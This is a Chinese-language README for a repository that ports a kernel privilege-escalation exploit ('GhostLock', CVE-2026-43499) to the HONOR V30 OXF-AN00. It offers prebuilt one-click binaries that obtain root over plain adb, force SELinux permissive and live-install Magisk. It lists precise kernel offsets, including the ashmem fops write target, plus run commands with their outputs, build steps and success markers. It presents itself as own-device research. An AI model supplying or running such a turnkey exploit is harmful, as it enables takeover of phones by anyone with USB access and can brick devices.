# OXF-AN00 GhostLock 适配包

> **HONOR V30（OXF-AN00）· Kirin 990 4G · HarmonyOS 4.2.x · Linux 5.10.43 · aarch64**
> 基于 [IonStack-EBG](https://github.com/WM-BT/IonStack-EBG)（EBG-AN00 实现）
> 与 [oxf-an10-port](https://github.com/jacket98/oxf-an10-port)（移植方法论）做的 **CVE-2026-43499 / GhostLock 偏移移植**
>
> 目标：一键 uid=0 + SELinux 真 permissive + Magisk live 安装，
> 全部只用普通 `adb shell`，不需要解锁 bootloader、不需要 `adb root`。

本仓库是 OXF-AN00 的完整适配包，包含三部分：

- **开箱即用的成品**：`repro/bin/oxf-an00-onefile`（Android 单文件）与 `repro/bin/oxf-an00-onefile.exe`（Windows 启动器）；
- **自包含的源码树**：`lion-port/`，装好 Android NDK 后一条命令即可重新编译（见 §4.1 与 [BUILD.md](BUILD.md)）；
- **可复核的文档**：偏移怎么算、怎么验证、真机实测结果、踩过的坑（见 §7 后的「文档导航」与 `docs/`）。

| 你是… | 从哪里看起 |
| --- | --- |
| 只想在手机上用 | 下面「快速开始」，下载 Release 里的 `oxf-an00-onefile.exe` |
| 想自己编译 / 改偏移 / 适配别的机型 | §4.1、[BUILD.md](BUILD.md)、[`docs/移植记录.md`](docs/移植记录.md)、[`docs/兼容性.md`](docs/兼容性.md) |
| 想核对偏移与真机证据 | §6、[`docs/偏移与校验.md`](docs/偏移与校验.md)、[`docs/实测记录.md`](docs/实测记录.md) |

> ⚠️ 内核漏洞利用有 panic / 变砖风险，**仅限自有设备的安全研究**，先备份数据；详见 §8。

---

## 快速开始（普通用户）

1. 电脑安装 `adb` 并加入系统 `PATH`（命令行能直接运行 `adb version` 即可）。
2. 打开手机：开发者选项里打开 **USB 调试** 与 **「仅充电」时允许调试**；插上电脑，USB 模式选「仅充电」。
3. 到 Release 页面下载 `oxf-an00-onefile.exe`（Windows 一键入口；Android 端单文件为 `oxf-an00-onefile`）。
4. 双击 `oxf-an00-onefile.exe`，按菜单输入功能序号并回车：`0` 状态 / `1` root shell / `2` Magisk 接管 / `3` 软重启 / `4` 启动已安装模块 / `check` 环境自检。

- 只支持 **HONOR V30（OXF-AN00）/ HarmonyOS 4.2.x / 内核 5.10.43**，其它机型或固件不要直接套用（见 §1、[`docs/兼容性.md`](docs/兼容性.md)）。
- 重启后 live Magisk 与 root 中继会消失（文件保留），重新运行一次即可。
- 没有 Windows、想自己编译，或想了解 onefile / exe 的打包与 CI 流程：见 §4.1 与 [BUILD.md](BUILD.md)。

---

## ❤️ 支持作者

所有项目由个人业余维护。如果它帮到了你，欢迎通过爱发电支持我，用于覆盖开发成本：

[![爱发电](https://img.shields.io/badge/爱发电-支持作者-946ce6?style=flat-square)](https://afdian.com/a/classier661)

👉 https://afdian.com/a/classier661

## 0. 大量尝试下的结论

**能做，而且偏移不是猜的。**

`oxf-an00-20261127/BOOT.img`（分析用的固件提取目录，不随仓库分发）是 gzip 压缩的完整内核 Image，里面带完整的
kallsyms。本仓库的 `tools/extract_kallsyms.py` 把它还原成 **206,378 条符号**，
`oxf-an00-20261127/kernel/symbols.txt` 给的 **30 个外部锚点中 24 个符号地址
全部精确命中**（其余 6 个是结构体/代码旁证）。在此基础上重算了 target 需要的
**53 项偏移**，
并用镜像里的静态数据反证了 `task_struct` / `cred` / `ashmem_misc` /
`configfs_buffer` / `selinux_state` 的内部偏移。

> 结论要点：OXF-AN00 与 EBG-AN00 是**同一内核分支的兄弟 build** —— `.data` 里
> 一大批符号地址完全相同（`init_task`、`mem_section`、`max_pfn`、`cred_jar`、
> `runqueues`、`audit_*`、`ashmem_misc` …），但 **.text 整体位移**、
> `selinux_state`/`selinux_avc` 各差 `-0x20`、`ashmem_fops` 差 `+0x840`、
> `anon_pipe_buf_ops` 差 `+0xb80`。所以 **EBG 的二进制不能直接跑**，必须按新
> 偏移重编 —— 这正是本仓库做的事。

**这不是纸上推演：2026-12-05 在 OXF-AN00 / 4.2.0.125 测试机上实测，第一轮 16.5 秒
提权成功，uid=0 + permissive + Magisk 31.1 全部到位，真机 kallsyms 对账 25/25 全中。**
详见 [docs/实测记录.md](docs/实测记录.md)。

| | 状态 |
| --- | --- |
| 符号偏移（53 项） | ✅ 从内核 Image 的 kallsyms 重算，30 锚点交叉验证 |
| 结构体偏移 | ✅ 镜像静态数据 + llvm-objdump 反汇编双重反证 |
| target 源码/构建 | ✅ NDK r30 实测编译通过；自包含源码树，产出 AArch64 四件套 + `oxf-an00-onefile` 单文件 |
| 目标常量落地 | ✅ 预处理级 + 二进制级自检通过（旧 EBG 常量已全部消失） |
| **真机链路** | ✅ **已实测**（OXF-AN00 / 4.2.0.125）：`uid=0` + permissive + Magisk 31.1 一次成功 |
| **交付入口** | ✅ `oxf-an00-onefile`（内嵌提权核心 + `ghostlock.sh` + Magisk payload）/ `oxf-an00-onefile.exe`；打包层不改 exploit 本体，内嵌资源与 exe 内嵌校验通过 |
| **单文件 `ghostlock`** | ✅ 冷启动实测：`adb shell /data/local/tmp/ghostlock` → root shell（22.99s，2/2 冷启动一次命中） |
| 真机偏移对账 | ✅ `/proc/kallsyms` 25 符号 + 5 派生断言全部一致 |
| Zygisk / LSPosed | ✅ 已验证：Magisk 自带 Zygisk 可用；Zygisk Next / LSPosed 模块用本工具的软重启/功能 4 加载后生效（见 §6.3） |

真机细节、完整日志与对账输出见 **[docs/实测记录.md](docs/实测记录.md)**。

---

## 1. 设备基线

| 项 | 值 |
| --- | --- |
| 机型 | HONOR V30（**OXF-AN00**，`HWOXF`），6.57" — 与 OXF-AN10（V30 Pro）同代 |
| SoC | Kirin 990 4G（arm64，39-bit VA / 4K page） |
| 内核 | **Linux 5.10.43** aarch64（`_text = 0xffffffc010000000`） |
| 系统 | HarmonyOS 4.2.x（`104.0.0.xxxC00`，user build） |
| BOOT.img | 30 MB；`ANDROID!` v2 头，page=0x800，**kernel_addr=0x80000**，gzip 内核 |
| 需要 | 开 USB 调试、USB 连接方式选「传输文件」 |
| 不需要 | root、解锁 bootloader、TWRP、`adb root` |

---

## 2. 与相近机型的偏移差异（重点）

只列**不一样**的；没列的全部相同（完整表见 [`docs/偏移与校验.md`](docs/偏移与校验.md)）。

| 符号 | **OXF-AN00（本包）** | EBG-AN00 | OXF-AN10 |
| --- | --- | --- | --- |
| `init_cred` | **0x34a46a0** | 0x34a46a8 | 0x34a44e8 |
| `selinux_state` / `enforcing` | **0x3e13ac8** | 0x3e13ae8 | 0x3dc0a28 |
| `selinux_avc` | **0x3e12280** | 0x3e122a0 | 0x3dbf1e0 |
| `ashmem_misc` | **0x3b02ab8** | 0x3b02ab8 | 0x3b02ab8 |
| `ashmem_misc.fops`（写目标） | **0x3b02ac8** | 0x3b03108（EBG target.h 值） | 0x3b02958 |
| `ashmem_fops` | **0x2ed3410** | 0x2ed2bd0 | 0x2ec9230 |
| `configfs_read_file` | **0x5931cc** | 0x593238 | 0x59188c |
| `configfs_write_bin_file` | **0x5940d0** | 0x59413c | 0x592790 |
| `noop_llseek` | **0x466cf0** | 0x466d38 | 0x465358 |
| `anon_pipe_buf_ops` | **0x2e331c8** | 0x2e32648 | 0x2e28e88 |
| `random_table[4].data`（boot_id oracle） | **0x3acb880** | 0x3acbec0 | 0x3de6afc |
| `sysctl_bootid` | **0x3e39cdc** | 0x3e39d1c | 0x3e39d1c |
| `worker_thread` / `rcu_gp_kthread` | **0x102910 / 0x1e2974** | 0x1028e0 / 0x1e2944 | 0x102a10 / 0x1e0840 |
| `P0_PHYS_OFFSET` / `P0_KERNEL_PHYS_LOAD` | **0x0 / 0x80000** | 0x40000000 / 0x40000000 | 0x0 / 0x80000 |

**最容易踩的坑**：`ashmem_misc` 在三个 build 里都在 `0x3b02ab8`，但
`&ashmem_misc.fops` 必须是 `+0x10`。EBG 的 `target.h` 写的是 `0x3b03108`
（那是 EBG 自己 build 里 `ashmem_misc` 的位置），直接抄过来会**野写 0x640 字节**。
本包用镜像数据证实了 `ashmem_misc+0x10 -> ashmem_fops`，所以取 `0x3b02ac8`。

---

## 3. 目录结构

```
.
├── BUILD.md                      # 构建 / CI / onefile 与 exe 说明
├── lion-port/
│   ├── build_oxf_an00.sh         # 自包含 NDK 构建（6 步：exp64 → hu → .so → ghostlock-core → onefile → 校验）
│   ├── src/ghostlock/            # ★ 提权核心 ghostlock + 自解压单文件入口 onefile
│   ├── src/common.h              #   公共内核利用源码（已随仓库自包含，无需再注入上游）
│   ├── src/kernelsnitch/         #   KASLR / futex 辅助头
│   ├── src/vmemmap.c / offset.h  #   vmemmap 探测与 target 选择
│   └── src/targets/
│       ├── OXF-AN00/             # ★ 完整 target：EBG 实现 + 本机偏移
│       │   ├── target.h          #   53 项偏移 + 结构体偏移（每项都有出处注释）
│       │   ├── offset.h          #   钉死 target 选择
│       │   ├── fops.c slide.c ...#   已按 target.h 宏化硬编码（见 docs/移植记录）
│       │   └── exp64/            #   futex/PI 写原语
│       └── EBG-AN00/             #   上游 EBG 参考 target（不参与 OXF-AN00 构建）
├── repro/                        # 一键复现（脚本 + 预编译二进制在 bin/）
│   ├── ghostlock.sh              #   0 状态 / 1 root shell / 2 Magisk / 3 软重启 / 4 启动模块 / check 自检
│   ├── ghostlock.bat             #   Windows 批处理入口（功能与 ghostlock.sh 一致）
│   ├── run_oxf_an00.sh           #   bash 版自动化（reboot → base → 提权 → Magisk）
│   ├── run_oxf_an00_ebg.sh       #   上游 EBG 风格（参考）
│   ├── 00_check.bat / 10_root.bat / soft_reboot.bat / exptry.bat  # 辅助/旧脚本
│   ├── bin/                      #   oxf-an00-onefile(.exe) + 旧四件套 cve-2026-43499 / cve-exp64 / hu / ghostlock + SHA256SUMS
│   ├── magisk-payload/           #   Magisk 31.1 live 安装所需二进制与脚本
│   ├── payload/                  #   magisk-43499-device.sh（setup.sh）/ grant.sh
│   └── testmodule/               #   post-fs-data / service 测试模块
├── tools/
│   ├── extract_kallsyms.py       # BOOT.img -> 内核 Image -> kallsyms 全表
│   ├── derive_offsets.py         # kallsyms -> 偏移表，并与 target.h 对账
│   ├── verify_offsets.py         # 无镜像自检：target.h / 预处理 / 二进制
│   ├── dump_live_kallsyms.sh     # 设备端：导出 target 关心的符号地址
│   ├── compare_live.py           # 真机 kallsyms ↔ target.h 逐项对账
│   ├── check_ghostlock_blobs.py  # 校验 ghostlock 内嵌载荷与独立文件一致
│   ├── pack_onefile.py           # 把 16 个资源打包成 .incbin 汇编 + manifest
│   ├── check_onefile.py          # 校验 onefile 内嵌资源与源文件逐字节一致
│   └── fix_tls.py                # PT_TLS.p_align -> 64（Bionic 硬性要求）
├── windows-launcher/             # Windows 启动器 launcher.cpp（内嵌 onefile，用 adb 驱动）
├── .github/workflows/build.yml   # 手动触发的 CI：构建两个产物，可选发布 Release
├── docs/
│   ├── 实测记录.md                # 2026-12-05 真机实测：结果 / 日志 / 对账
│   ├── logs/                     #   实测原始日志（exploit / magisk / kallsyms / 对比）
│   ├── 偏移与校验.md              # 53 项偏移全表 + 每项的取证方式
│   ├── 移植记录.md                # 从 BOOT.img 到可编译 target、再到真机验证
│   ├── 兼容性.md                  # 机型矩阵 + 自己移植的四步
│   └── 踩坑记录.md                # 17 个坑（含 EBG 偏移表里的两个陷阱、内置软重启、批处理 UTF-8 解析 bug）
└── LICENSE / NOTICE              # 同步上游
```

---

## 4. 快速开始

### 4.1 编译

源码树已自包含（公共内核利用源码与 `OXF-AN00` target 均在仓库内），无需再跑
`apply_port.sh` 注入上游。完整说明见 [BUILD.md](BUILD.md)。

```bash
cd lion-port
NDK=/path/to/android-ndk bash build_oxf_an00.sh
# 产物: repro/bin/oxf-an00-onefile（中间产物在 build/，脚本末尾自动自检）
```

Windows 启动器（可选，需 g++ / objcopy；CI 用 mingw-w64 交叉编译）：

```bash
cd windows-launcher
bash build_launcher.sh          # 产出 repro/bin/oxf-an00-onefile.exe
```

自检（构建脚本已内置，单独跑时）：

```bash
TC="$NDK/toolchains/llvm/prebuilt/linux-x86_64"   # Windows 下为 windows-x86_64
CC="$TC/bin/aarch64-linux-android26-clang"
python ../tools/verify_offsets.py \
    --target-h src/targets/OXF-AN00/target.h \
    --clang "$CC" --build-dir . \
    --binary build/OXF-AN00/bin/cve-2026-43499 \
    --binary build/embed/ghostlock_core
python ../tools/check_onefile.py ../repro/bin/oxf-an00-onefile build/onefile_staging
# 92/92 项一致 + 预处理 must/must_not + 二进制 AArch64/内嵌 ELF/标签 + onefile 内嵌资源一致
```

有 `BOOT.img` 时做**权威校验**（换机必做）：

```bash
python tools/extract_kallsyms.py BOOT.img -o out/
python tools/derive_offsets.py --symbols out/symbols.json --raw out/kernel.raw \
    --target-h lion-port/src/targets/OXF-AN00/target.h
# 期望最后一行: ALL OK: target.h 与内核镜像一致
```

### 4.2 上机

**方式 A：单文件（推荐）** —— `repro/bin/oxf-an00-onefile` 是一个 AArch64 静态 ELF，内嵌提权核心 `ghostlock`、`ghostlock.sh` 与 Magisk payload，首次运行自解压到 `/data/local/tmp/`：

```bash
adb push repro/bin/oxf-an00-onefile /data/local/tmp/
adb shell chmod 755 /data/local/tmp/oxf-an00-onefile
adb shell -t /data/local/tmp/oxf-an00-onefile        # 提权 → 交互式 root shell（-t 分配 pty）
adb shell /data/local/tmp/oxf-an00-onefile -c id     # 提权 → 以 root 执行一条命令
adb shell /data/local/tmp/oxf-an00-onefile 2         # 提权 → Magisk 接管
```

| 命令 | 功能 |
| --- | --- |
| `oxf-an00-onefile` / `-c 'id'` / `-f <脚本>` | 提权 → 交互式 root shell / 执行一条命令 / 执行脚本 |
| `oxf-an00-onefile --status` / `--exploit-only` | 只查中继 / 只提权 |
| `oxf-an00-onefile 0` / `1` / `2 [zip]` / `3` / `4` | 状态 / root shell / Magisk 接管 / 软重启 / 启动模块 |
| `oxf-an00-onefile check` | 环境自检 |

Windows 用户直接运行 `repro/bin/oxf-an00-onefile.exe`：它内嵌同一份 onefile，用系统 PATH 里的 `adb` 推送到手机并执行对应功能（无参数进入循环菜单，带参数如 `2` 执行一次即退出；`adb` 不在 PATH 时可用 `set ADB=C:\path\to\adb.exe` 指定），行为等价于 `repro/ghostlock.bat`。

> 旧四件套 `repro/bin/{cve-2026-43499,cve-exp64,hu,ghostlock}` 仍保留在 `bin/` 便于调试/降级：其中 `ghostlock` 即提权核心（静态二进制，内嵌 `.so` 与 `hu`；把内嵌载荷释放到 `/data/local/tmp/.ghostlock/` 后以 `LD_PRELOAD` 触发，等中继就绪后 exec `hu`，参数原样透传；`--status` 只查中继、`--exploit-only` 只提权、`--no-exploit` 跳过提权）。中继已在时（同一 boot 已提权过）不会重复释放/提权；中继不在且当前是 uid=0 时会明确报错退出（exploit 必须以 shell(2000) 运行）。

> Windows 下想要交互式 shell，用 `adb shell -t ...` 强制分配 pty；不加 `-t` 时 `hu` 走逐行读 stdin 模式（也能用）。

**方式 B：Windows 批处理** —— `repro/ghostlock.bat`（GBK + CRLF，双击运行；等价于 exe 的交互菜单，会自动把 `ghostlock`、`ghostlock.sh` 与 Magisk payload 推到手机再执行）：

```bat
repro\ghostlock.bat            :: 交互菜单
repro\ghostlock.bat 2          :: Magisk 接管
repro\ghostlock.bat 4          :: 启动已安装模块
```

> onefile 运行时会把同样的 `ghostlock` 与 `ghostlock.sh` 释放到 `/data/local/tmp/`，所以也可以直接 `adb shell sh /data/local/tmp/ghostlock.sh 2` 调脚本；手工单独推 `ghostlock.sh` 时需同时部署 `ghostlock` 与 Magisk payload（默认路径 `/data/local/tmp/ghostlock`、`/data/local/tmp/magisk-adb`，见 [`repro/README.md`](repro/README.md)）。

菜单/参数 `0`–`4` 与 `check` 的实测结果：

| 模式 | 功能 | 本机实测 |
| --- | --- | --- |
| 1 | root shell | ✅ |
| 2 | Magisk 接管（live 安装 + 授权 shell） | ✅ `31.1:MAGISK:R`、`su -c id` |
| 3 | 软重启（只重启框架，不重启内核；会重跑 post-fs-data → service → boot-complete，模块随之生效） | ✅ uptime 连续、root 中继仍在 |
| 4 | 启动已安装模块（在 Magisk Manager 安装模块后调用；等价于重跑 `setup.sh up`） | ✅ 迁移 modules_update、执行模块 post-fs-data/service、Zygisk/LSPosed 生效 |
| 0 | 状态（relay / Magisk / 模块 / Zygisk / LSPosed / permissive） | ✅ |
| check | 环境自检 | ✅ |

> 在 Magisk Manager 里安装模块后，模块文件会落到 `/data/adb/modules_update`（或带
> `update` 标记），需要“启动模块”才会真正生效：功能 4 会复用 `setup.sh up`
> 重新初始化 live Magisk，让 magiskd 重新走 post-fs-data → zygote → service →
> boot-complete，并验证模块脚本、Zygisk 注入与 LSPosed 状态。
>
> KernelSU / APatch 接管模式已移除：它们内置的 `late-load` 模块只面向 GKI KMI，
> 本机华为 vendor 5.10.43 无法加载（取证见 `docs/实测记录.md` §9.4）。
> exploit 侧仍保留 `KSU_LOAD=1` → `load_ko_lio` 钩子，可自备本内核专用 `.ko`。

> 脚本不再等 `uptime >= 120s`：无论开机多久都直接提权，未稳定时只打印一条警告
> （实测刚开机 ~25s 就触发会 panic 重启，建议重启后等约 2 分钟再跑；
> `SKIP_WAIT=1` 可关闭警告）。提权时会把 `ghostlock` 二进制打印的日志原样输出。

**方式 C：自动化脚本 / 手工调试** —— 适合开发者复现完整链路：

```bash
cd repro
bash run_oxf_an00.sh 2 --perf        # reboot -> base 泄露 -> 提权 -> Magisk -> 自检
```

其它脚本（`run_oxf_an00_ebg.sh` / `zy0.sh` / `oc_zygisk.sh` 等）、环境变量与 Windows 无 bash 环境的手工走法见 [`repro/README.md`](repro/README.md)。

---

## 5. 成功判据（真机，四项缺一不可）

```bash
adb shell "su -c id"
# uid=0(root) gid=0(root) groups=0(root),1000(system),2000(shell)

adb shell "/debug_ramdisk/magisk -v"
# 31.1:MAGISK:R

# ★ permissive 不要用 getenforce！本 build CONFIG_SECURITY_SELINUX_DEVELOP=n，
#   getenforce 恒为 Enforcing（get_selinux_enforcing = `mov w0,#1; ret`），
#   唯一可靠判据是「能不能做需要 MAC 放行的操作」：
adb shell "su -c 'mount -t tmpfs none /data/local/tmp/mt && echo MOUNT_OK'"
# MOUNT_OK

adb shell "su -c 'grep -ci zygisk /proc/\$(pidof zygote64)/maps'"
# > 0
```

分阶段判据（失败时定位用）：

| 阶段 | 日志判据 | 失败含义 |
| --- | --- | --- |
| slide | `slide-kaslr-ok base=0x...` | KASLR 泄露失败（tracefs 不可用 / 锚点错） |
| 提权 | `exploit completed ... root=1` | 链没中 / `TS_*` 偏移错 |
| CFI 通道 | `misc_fops == fake_fops`，`SET_NAME` 返回 0 | 写落到别处 → `ASHMEM_MISC_FOPS_OFF` 错 |
| permissive | `mount -t tmpfs` = MOUNT_OK | hvc3/policydb 布局不匹配 |
| Magisk | `magisk -v` 有版本号 | permissive 没生效 |
| Zygisk | zygote maps 里有 `libzygisk.so` | 注入时序 / 模块标记问题 |

---

## 6. 已验证 / 未验证（务必读）

### 6.1 真机已验证（OXF-AN00 · 4.2.0.125 · 2026-12-05）

| 项 | 证据 |
| --- | --- |
| 一次提权成功 | `exploit completed attempt=1/8 elapsed_ms=16512` |
| KASLR | `slide-kaslr-ok base=ffffffd614680000`；`worker_thread+0x590` 与 `base+0x102ea0` 双向吻合 |
| CFI 通道 | `restore misc_fops=…182ac8 <- …553410`（减 base = `0x3b02ac8` / `0x2ed3410`） |
| boot_id oracle | `random_table[4].data` 读→写→读回均为 `0x3e39cdc`，`ret=8` |
| root | `hu -c id` / `su -c id` → `uid=0(root)` |
| permissive | `mount -t tmpfs` = `MOUNT_OK`；`dmesg` 里 `avc: denied` = 0 |
| Magisk | `31.1:MAGISK:R`、`magiskd` 运行、`/data/adb/magisk` 就位 |
| 稳定性 | 无 panic/oops（pstore 为空）、uptime 连续、无重启 |
| **偏移表** | 真机 `/proc/kallsyms` **25 个符号 + 5 项派生断言全部一致** |
| **单文件入口** | 冷启动 `ghostlock -c` → `uid=0(root)`；`-tt` 交互式 root shell；`--status` / `--exploit-only` 正常 |
| **多模式脚本** | `ghostlock.sh 2` → Magisk 31.1 + `su -c id`；`0` 状态、`1` root shell、`check` 自检正常；`3` 软重启正常（只重启框架，并重跑 Magisk 生命周期让模块生效）；`4` 启动模块 → 测试模块脚本执行、Zygisk/LSPosed 生效 |
| **2026-12-20 修复后复测** | 新 `ghostlock` 冷启动命中（另 1 次 CFI 概率失败、重启后命中）；`ghostlock.sh 2/3/4/0/check` 全过；root shell 内运行 `ghostlock` 正常；`ZYGISK=0` 覆盖路径验证通过（见 `docs/实测记录.md` §13） |

完整日志与对账输出：**[docs/实测记录.md](docs/实测记录.md)**、
[`docs/logs/`](docs/logs/)。

> `oxf-an00-onefile` / `.exe` 是 2026-12-20 新增的**打包入口**：内嵌的 `ghostlock`、`ghostlock.sh` 与 Magisk payload 就是上表已实测的文件（`tools/check_onefile.py` 逐字节校验），打包层不修改 exploit 本体；打包与校验说明见 `docs/实测记录.md` §14。

### 6.2 离线已验证

* 内核 Image 解压、kallsyms 还原：206,378 符号；`symbols.txt` 的 30 个锚点中 24 个符号地址精确命中（另 6 个是结构体/代码旁证）；
* 53 项偏移与 target.h 逐项一致（`derive_offsets.py` ALL OK）；
* `init_task` 的 tasks 自环 / pid / tgid / real_cred / cred / comm / pi_blocked_on；
* `init_cred` 的 usage=4、uid@0x04、caps@0x28~0x48、security@0x78、user_ns@0x88；
* `ashmem_misc` 的 name→"ashmem"、fops→`ashmem_fops`；
* `configfs_buffer` 的 page/needs_read_fill/bin_buffer/bin_buffer_size/cb_max_size；
* `selinux_state` 的 avc@0x48 / policy@0x50 / permissive_map@0x238；
* 构建产物 AArch64、带 `oxf_an00_kirin990_v5.10-43_4.2` 标签，旧 EBG 常量全部消失。

### 6.3 已知限制 / 注意事项

1. **Zygisk / LSPosed**：已验证可用。
   - Magisk 自带的 Zygisk 可用：`magisk --sqlite "select * from settings"` 里
     `zygisk=1`，`/proc/$(pidof zygote64)/maps` 有 `libzygisk` 注入。
   - Zygisk Next / LSPosed 模块也可用，但**必须用本工具提供的软重启 / 模块重载**
     （`ghostlock.sh 3` 或 `4`，后者等价于重跑 `setup.sh up`）来加载模块；不要用
     手机系统/管理器自带的软重启，它在 live Magisk 下加载模块有 bug
     （见 `docs/踩坑记录.md` 第 16 条）。
   - 若改用 Zygisk Next（zygisksu 模块），需要关闭 Magisk 内置开关：
     `ZYGISK=0 sh /data/local/tmp/magisk-adb/setup.sh up`。
2. **KernelSU / APatch 接管**：本机（华为 vendor 5.10.43，无 GKI KMI）**无法**用
   管理器内置的 `late-load` 模块接管（取证见 `docs/实测记录.md` §9.4）；
   `ghostlock.sh` 已移除对应模式，exploit 侧仍保留 `KSU_LOAD=1` 的
   `load_ko_lio` 钩子（`fops.c`），需自备为该内核单独编译的 `kernelsu.ko` /
   `kernelpatch.ko`。boot.img 因 bootloader 锁 + AVB 不可改。
3. **多轮成功率**：累计 5 次冷启动中 4 次第 1 轮命中，1 次在 CFI 阶段失败
   （`misc_fops mismatch`、`SET_NAME=-1/25`，本 boot 留下污染标记，需 `adb reboot`
   后重试，重启后第 1 轮命中）。上游统计单轮 30~50%，失败时如实报错并提示重启；
   脚本/单文件入口不再自动等待开机稳定（见 §4.2 的警告）。
4. **重启后**：Magisk 是 live 安装，重启后 `magiskd` 与中继都不在（文件保留），
   重跑一次即可。

> 原「来自 BOOT.img 头的 `P0_PHYS_OFFSET` / `P0_KERNEL_PHYS_LOAD`」担忧已被真机
> 证伪：`pipe physrw done=1 root=1 kaslr=1`，说明物理布局参数正确。

---

## 7. 本包改了什么（相对上游 EBG-AN00）

| 改动 | 文件 | 说明 |
| --- | --- | --- |
| 重写偏移表 | `target.h` | 53 项按镜像重算；新增 `TS_WALK_*` / `KIMG_ADDR` / `HKIP_*` 派生宏 |
| 钉死 target | `offset.h` | 防止 `-I` 顺序导致选错 |
| 去硬编码 | `fops.c` | `-0x538`→`TS_TASKS_OFF`、`0x540/0x7f0`→`TS_WALK_*`、`0x818/0xD00`→`TS_BLIND_*`、`0x900`→`TS_PI_BLOCKED_ON_OFF`、`0x42b0000/0x42b1000`→`HKIP_*`、diag 的 boot_id/ashmem 字符串→`snprintf(KIMG_ADDR(...))` |
| KASLR 锚点 | `slide.c` | `worker_thread 0x102910` / `rcu_gp_kthread 0x1e2974`（size 不变 0x960/0x1aa8） |
| 构建 | `build_oxf_an00.sh` | 自包含源码树（不再需要 `apply_port.sh`）+ 6 步构建：`-Wl,--strip-all`（exp64 9MB→0.9MB）、先 `fix_tls` 再 `.incbin`、最后打包 onefile 并自检 |
| **单文件入口** | `src/ghostlock/` | `ghostlock`：静态二进制，内嵌 `.so` + `hu`；`onefile`：自解压总入口，内嵌提权核心 + `ghostlock.sh` + Magisk payload，一条命令 → root shell 或四功能（见 §4.2、[BUILD.md](BUILD.md)） |
| **多模式脚本** | `repro/ghostlock.sh` | 1 root shell / 2 Magisk / 3 软重启 / 4 启动已安装模块 / 0 状态 / check 自检；KernelSU、APatch 因仅支持 GKI 已移除（保留 `KSU_LOAD` 钩子） |
| **Windows 入口** | `repro/ghostlock.bat` / `repro/bin/oxf-an00-onefile.exe` | 批处理与 `ghostlock.sh` 同功能；exe 为原生启动器（内嵌 onefile，用 adb 驱动，菜单循环）；已移除旧 `一键root.bat`、`模块加载器.bat` |
| 工具链 | `tools/*.py` | 可复现的偏移推导 + 三层自检 + 真机对账 + onefile 打包/内嵌资源校验 |
| CI | `.github/workflows/build.yml` | 仅手动触发的 GitHub Actions：构建 onefile + exe，可选发布 Release |
| 校验清单 | `repro/bin/SHA256SUMS` | `oxf-an00-onefile` 与旧四件套的 SHA-256（构建脚本自动生成），便于核对二进制与源码 |

---

## 文档导航

| 文档 | 内容 | 适合谁 |
| --- | --- | --- |
| [README.md](README.md) | 项目总览、快速开始、成功判据、已知限制 | 所有人 |
| [BUILD.md](BUILD.md) | 本地构建、onefile / exe 打包流程、GitHub Actions 与 Release 发布 | 想编译 / 发版的人 |
| [`repro/README.md`](repro/README.md) | 设备端脚本、环境变量、无 bash 环境手工走法、验证命令 | 上手调试的人 |
| [`docs/实测记录.md`](docs/实测记录.md) | 2026-12-05 ~ 12-20 真机实测全过程与日志索引 | 想看证据的人 |
| [`docs/偏移与校验.md`](docs/偏移与校验.md) | 53 项偏移全表 + 每项取证方式 + 自校验命令 | 核对 / 移植偏移的人 |
| [`docs/移植记录.md`](docs/移植记录.md) | 从 `BOOT.img` 还原 kallsyms、重算偏移、构建 target 的全过程 | 移植到新机型的人 |
| [`docs/兼容性.md`](docs/兼容性.md) | 机型矩阵、相近机型差异速查、自己移植的四步 | 换机型的人 |
| [`docs/踩坑记录.md`](docs/踩坑记录.md) | 17 个坑：症状 / 根因 / 判据 | 遇到问题先查这里 |
| [`docs/logs/`](docs/logs/) | 真机原始日志（exploit / Magisk / kallsyms 对账） | 复核数据 |

---

## 8. 免责声明

> 本项目**仅用于安全研究、漏洞分析与自有设备的学习测试**。
> 未经授权对他人设备实施提权、入侵或破坏可能违反法律法规，后果自负。
> 使用前请确认你拥有该设备的合法处置权。
> 内核漏洞利用有 panic/变砖风险，**先备份数据**。

## License

**GPL-3.0**（沿用上游 IonStack-EBG；`repro/` 与 `lion-port/` 中的第三方组件见 `NOTICE`）。
